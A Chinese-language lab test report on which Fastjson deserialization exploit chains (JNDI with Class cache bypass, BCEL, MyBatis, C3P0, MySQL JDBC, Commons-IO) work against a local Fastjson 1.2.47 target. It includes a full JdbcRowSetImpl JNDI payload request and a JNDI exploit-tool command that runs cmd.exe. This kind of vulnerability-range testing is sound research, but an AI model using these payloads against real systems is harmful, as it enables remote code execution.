# Fastjson 1.2.47 与 1.2.47~1.2.68 区间 POC 兼容性测试报告

- 测试时间：2026-07-11
- 靶场地址：`http://127.0.0.1:7070`
- Fastjson：`1.2.47`
- JDK：`1.8.0_191`
- Burp 代理：`127.0.0.1:8080`
- 安全边界：所有命令执行、文件读取、文件写入证明均限制在项目 `poc-temp` 目录内。

## 一、结论

| POC | 当前页面状态 | 实测结果 | 证据 |
|:--|:--|:--|:--|
| `v147-bcel` | `1.2.47` 可用 | 成功 | `poc-temp\write\v147-bcel-proof.txt` |
| `v147-mybatis` | `1.2.47` 可用 | 成功 | `poc-temp\write\v147-mybatis-single-proof.txt` |
| `v147-c3p0` | `1.2.47` 可用 | 成功 | `poc-temp\write\v147-c3p0-proof.txt` |
| `v147-jndi` | `1.2.47` 可用 | 复测成功 | `poc-temp\write\v147-jndi-parse-proof.txt` |
| `v168-mysql` | `1.2.47` 可用 | 成功 | `poc-temp\write\v168-mysql-yso-proof.txt` |
| `v168-readfile` | `1.2.47` 灰色预览 | 未达到成功标准 | 返回 `UnsupportedOperationException`，无 `CharSequenceReader#charSequence` 特征 |
| `v168-write-jdk8` | `1.2.47` 灰色预览 | 未达到成功标准 | 只创建空文件，未写入源文件内容 |

页面已调整：`1.2.47` 默认展示的可用 POC 恢复为 `v147-jndi`。`1.2.60/1.2.61/1.2.67` JNDIConfiguration/Shiro 边界链只在对应版本点亮，不再在 `1.2.47` 下误亮。

## 二、Fastjson 1.2.47 可用 POC

### 2.0 JNDI + Class 缓存绕过

前置条件：

- Fastjson `1.2.47`
- JDK8
- 本地 JNDI 工具：`JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar`
- 当前 JDK `1.8.0_191` 需要使用工具输出的 `trustURLCodebase=false 且有 Tomcat/SpringBoot classpath` 那条 RMI 地址。

JNDI 工具启动示例：

```powershell
<JDK8_HOME>\bin\java.exe -jar <TOOL_DIR>\JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar -C "cmd.exe /c echo FASTJSON_V147_JNDI_PARSE_PROOF_20260711><LEGACY_PROJECT_ROOT>/poc-temp/write/v147-jndi-parse-proof.txt" -A 127.0.0.1
```

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "a": {
    "@type": "java.lang.Class",
    "val": "com.sun.rowset.JdbcRowSetImpl"
  },
  "b": {
    "@type": "com.sun.rowset.JdbcRowSetImpl",
    "dataSourceName": "rmi://127.0.0.1:1099/替换为JNDI工具输出的高版本RMI路径",
    "autoCommit": true
  }
}
```

预期结果：

- HTTP 通常返回 `set property error, autoCommit`，这是 JNDI 执行后的后续异常。
- JNDI 工具控制台出现 RMI 请求日志。
- 写入证明文件：`poc-temp\write\v147-jndi-parse-proof.txt`
- 证明内容：`FASTJSON_V147_JNDI_PARSE_PROOF_20260711`

### 2.1 BCEL + Class 缓存绕过

前置条件：

- Fastjson `1.2.47`
- JDK8
- `tomcat-dbcp:8.5.42`

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v147-bcel-real.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 响应通常为 JDBC driver 创建失败，这是触发 `connection` getter 后的正常现象。
- 写入证明文件：`poc-temp\write\v147-bcel-proof.txt`
- 证明内容：`FASTJSON_V147_BCEL_PROOF_20260711`

### 2.2 MyBatis + BCEL

前置条件：

- Fastjson `1.2.47`
- JDK8
- `mybatis:3.5.5`

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v147-mybatis-single.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 响应通常出现 `ClassCastException ... cannot be cast to java.sql.Driver`，这是命令执行后的后续异常。
- 写入证明文件：`poc-temp\write\v147-mybatis-single-proof.txt`
- 证明内容：`FASTJSON_V147_MYBATIS_SINGLE_PROOF_20260711`

### 2.3 C3P0 二次反序列化

前置条件：

- Fastjson `1.2.47`
- `c3p0:0.9.5.4`
- 可加载 TemplatesImpl 相关 JDK 类

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v147-c3p0-real.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 响应通常出现 `set property error, userOverridesAsString`，这是二次反序列化触发后的正常异常。
- 写入证明文件：`poc-temp\write\v147-c3p0-proof.txt`
- 证明内容：`FASTJSON_V147_C3P0_PROOF_20260711`

## 三、1.2.47~1.2.68 区间 POC 在 1.2.47 上的结果

### 3.1 MySQL JDBC 反序列化

前置条件：

- 当前 Maven 参数：`-Dmysql.version=5.1.47`
- 启动 fake MySQL：`poc-temp\tools\MySQL_Fake_Server\server.py`
- fake MySQL 配置中的 `mysql_cc6_write` 写入项目 `poc-temp\write`

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v168-mysql-yso-cc6.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 响应 `parsedType=com.mysql.jdbc.JDBC4Connection`
- 写入证明文件：`poc-temp\write\v168-mysql-yso-proof.txt`
- 本轮证明内容：`FASTJSON_V168_MYSQL_ON_1247_PROOF_20260711`

结论：`v168-mysql` 在 Fastjson `1.2.47` + MySQL Connector/J `5.1.47` 下可用。

### 3.2 Commons-IO 报错读文件

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v168-readfile-local-byte.json 的完整内容粘贴到这里>
```

成功标准：

- 在 `1.2.68` 上，成功特征是响应中出现 `org.apache.commons.io.input.CharSequenceReader#charSequence`。

本轮 `1.2.47` 实际结果：

```text
失败: UnsupportedOperationException: null
```

结论：本轮不把它标为 `1.2.47` 可用，只保留灰色预览。

### 3.3 Commons-IO JDK8 写文件

Burp 请求：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v168-commons-io-copy-write.json 的完整内容粘贴到这里>
```

成功标准：

- `poc-temp\write\v168-commons-io-copy-write-proof.txt` 存在，并且内容等于源文件 `poc-temp\read\v168-write-source.txt`。

本轮 `1.2.47` 实际结果：

```text
HTTP success=true，但目标文件内容为空。
```

结论：只能说明对象链创建了文件句柄，不能证明真实内容写入。本轮不把它标为 `1.2.47` 可用，只保留灰色预览。

## 四、页面与脚本更新

已更新文件：

- `src\main\resources\templates\login.html`
- `src\main\resources\static\payloads\v147-bcel-real.json`
- `src\main\resources\static\payloads\v147-mybatis-single.json`
- `src\main\resources\static\payloads\v147-c3p0-real.json`
- `test_page_compat.py`
- `test_page_pocs.py`
- `poc-temp\tools\MySQL_Fake_Server\config.json`

验证命令：

```powershell
python test_page_compat.py
python test_page_pocs.py
```

验证结果：

- `test_page_compat.py`：通过。Fastjson `1.2.47` 默认 POC 为 `v147-jndi`。
- `test_page_pocs.py`：通过。当前 30 个页面 smoke 项均可发包并返回可读响应。
- 页面实际 `/payloads/...` 静态文件已重测：`v147-bcel`、`v147-mybatis`、`v147-c3p0` 均能重新写入本轮 `20260711` 证明文件。
